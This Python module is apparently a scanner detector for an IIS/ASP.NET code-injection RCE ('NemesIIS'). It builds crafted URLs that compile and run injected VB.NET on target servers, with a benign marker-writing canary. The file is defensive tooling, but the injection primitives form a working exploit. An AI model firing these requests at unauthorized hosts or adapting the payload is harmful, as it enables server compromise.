"""CVE-2026-142748 (NemesIIS) detector.

Unauthenticated RCE in IIS + classic ASP.NET Framework (.NET 3.5, 4.6.2-4.8.1),
fixed in Microsoft's 2026-12-08 cumulative updates. A code-generation injection
in VBCodeGenerator lets a crafted URL compile a WinSxS ASP.NET page as VB.NET and
run injected code in `Shared Sub New`.

IIS-Sentinel uses this strictly as a NON-DESTRUCTIVE canary: the injected code
only writes a fixed marker plus `System.Environment.MachineName`, and sets a
response header echoing a per-run nonce. A marker in the response proves that
attacker-controlled code executed on the host -- without running any OS command,
touching the filesystem, or changing state. This mirrors the upstream
proof-of-concept (dinosn/CVE-2026-142748, MIT), which it credits and adapts.

Arbitrary OS-command execution is intentionally NOT implemented here.
"""
from __future__ import annotations

import random
import re
from typing import Any, Dict, List, Tuple

from iis_sentinel import netutil
from iis_sentinel.detectors.base import Detector, Finding

# --- Injection primitives (adapted verbatim from dinosn/CVE-2026-142748, MIT) ---
LS = "%E2%80%A8"  # U+2028 line separator: ends the #ExternalSource line
LQ = "%E2%80%9C"  # U+201C / U+201D: curly quotes, legal in Windows file names,
RQ = "%E2%80%9D"  # used to open/close VB.NET string literals
_HEADER = "X-NemesIIS"

_WRITE_MARK = (
    "Write(" + LQ + "NEMESIIS-R" + RQ + ")",
    "Write(" + LQ + "CE:" + RQ + ")",
)
_WRITE_HOST = ("Write(System.Environment.MachineName)",)

# The injected VB.NET body. It writes the marker + machine name and the nonce
# header, then flushes and ends the response. It runs NOTHING else.
_UNIVERSAL_BODY = (
    ":" + RQ + ",1)",  # closes #ExternalSource("...",1)
    "%23If%20P=0",
    "End%20Sub",
    "Shared%20Sub%20New",
    "Dim%20r=HttpContext.Current.Response",
) + tuple("r." + line for line in _WRITE_MARK + _WRITE_HOST) + (
    "r.Headers(" + LQ + _HEADER + RQ + ")=" + LQ + "{nonce}" + RQ,
    "r.Flush",
    "r.End",
    "End%20Sub",
    "Sub%20R(__ctrl)",
    "%23Const%20P=1",
    "%23EndIf",
)

# WinSxS directories carrying an ASP.NET page that compiles as VB.NET.
# (Complete list adapted from dinosn/CVE-2026-142748, MIT.)
WINSXS_DIRS = (
    # x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    # amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    # arm64
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
)

# WinSxS pages (not default.aspx) that also compile as VB.NET. (dir, page)
WINSXS_PAGES: Tuple[Tuple[str, str], ...] = (
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.17763.1_en-us_2af6e2a5d0b64d6c", "logon.aspx"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.20348.1_en-us_c39ff644419377e9", "logon.aspx"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.14393.0_en-us_67a5643b8f3f85d7", "logon.aspx"),
)

_MARKER_RE = re.compile(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})")
_BUILD_RE = re.compile(r"_4\.0\.([\d.]+)_")
DEFAULT_UA = "iis-sentinel/1.0 (+authorized-scan)"


def _build_of(winsxs_dir: str):
    """Best-effort ASP.NET build hint parsed from the WinSxS directory name."""
    m = _BUILD_RE.search(winsxs_dir)
    return ("4.0." + m.group(1)) if m else None


def path_universal(winsxs_dir: str, nonce: str, page: str = "default.aspx") -> str:
    """Build the crafted request path that compiles and runs the canary."""
    lines = tuple(line.replace("{nonce}", nonce) for line in _UNIVERSAL_BODY)
    return (
        "/(X(A))/" + LS.join(lines + ("'",))
        + "/..." * 8 + "/Windows/WinSxS/" + winsxs_dir
        + "/" + page + "/" + "s" * 42 + "/..?" + "\\.." * 14 + "?x"
    )


class NemesIISDetector(Detector):
    cve = "CVE-2026-142748"
    name = "NemesIIS"
    severity = "CRITICAL"   # unauthenticated RCE
    DEFAULT_TARGETS: List[Tuple[str, int]] = [("https", 443), ("http", 80)]

    def targets(self, opts: Dict[str, Any]) -> List[Tuple[str, int]]:
        override = opts.get("nemesiis_targets")
        return list(override) if override else list(self.DEFAULT_TARGETS)

    def _candidates(self, opts: Dict[str, Any]) -> List[Tuple[str, str]]:
        page = opts.get("page", "default.aspx")
        if opts.get("winsxs"):
            return [(opts["winsxs"], page)]
        cands: List[Tuple[str, str]] = [(d, page) for d in WINSXS_DIRS]
        cands += list(WINSXS_PAGES)
        limit = opts.get("max_candidates")
        if limit:
            cands = cands[:limit]
        return cands

    def check(self, host: str, scheme: str, port: int, opts: Dict[str, Any]) -> Finding:
        tls = scheme == "https"
        timeout = float(opts.get("timeout", 15.0))
        insecure = bool(opts.get("insecure", False))
        ua = opts.get("user_agent", DEFAULT_UA)
        nonce = "%08x" % random.randrange(16 ** 8)
        host_header = host if port in (80, 443) else f"{host}:{port}"

        consecutive_400 = 0
        consecutive_403 = 0
        last_status = -1

        for winsxs_dir, page in self._candidates(opts):
            path = path_universal(winsxs_dir, nonce, page)
            request = (
                "GET " + path + " HTTP/1.1\r\n"
                "Host: " + host_header + "\r\n"
                "User-Agent: " + ua + "\r\n"
                "Accept: */*\r\n"
                "Connection: close\r\n"
                "\r\n"
            ).encode("ascii")
            try:
                raw = netutil.raw_send(host, port, tls, request, timeout, insecure)
            except OSError as exc:
                return self._error(host, scheme, port, exc)

            head, body = netutil.split_response(raw)
            if netutil.is_chunked(head):
                body = netutil.dechunk(body)
            last_status = netutil.status_code(head)

            match = _MARKER_RE.search(body)
            if match:
                machine = match.group(1).decode("latin-1", "replace")
                return self._vuln(
                    host, scheme, port,
                    f"RCE confirmed (injected code ran); host machine name = {machine}",
                    machine_name=machine, winsxs=winsxs_dir, page=page,
                    aspnet_build=_build_of(winsxs_dir),
                    status=last_status, channel="body",
                )
            header_re = rb"(?im)^x-nemesiis:[ \t]*" + nonce.encode("ascii") + rb"[ \t]*\r?$"
            if re.search(header_re, head):
                return self._vuln(
                    host, scheme, port,
                    "RCE confirmed via X-NemesIIS header echo (body rewritten by proxy)",
                    winsxs=winsxs_dir, page=page, aspnet_build=_build_of(winsxs_dir),
                    status=last_status, channel="header",
                )

            consecutive_400 = consecutive_400 + 1 if last_status == 400 else 0
            consecutive_403 = consecutive_403 + 1 if last_status == 403 else 0
            if consecutive_400 >= 2:
                return self._safe(host, scheme, port,
                                  "likely patched (repeated HTTP 400 Bad Request)",
                                  last_status=last_status)
            if consecutive_403 >= 3:
                return self._safe(host, scheme, port,
                                  "filtered / WAF (repeated HTTP 403)", last_status=last_status)

        return self._safe(host, scheme, port,
                          "no marker (patched, not classic ASP.NET, or filtered)",
                          last_status=last_status)
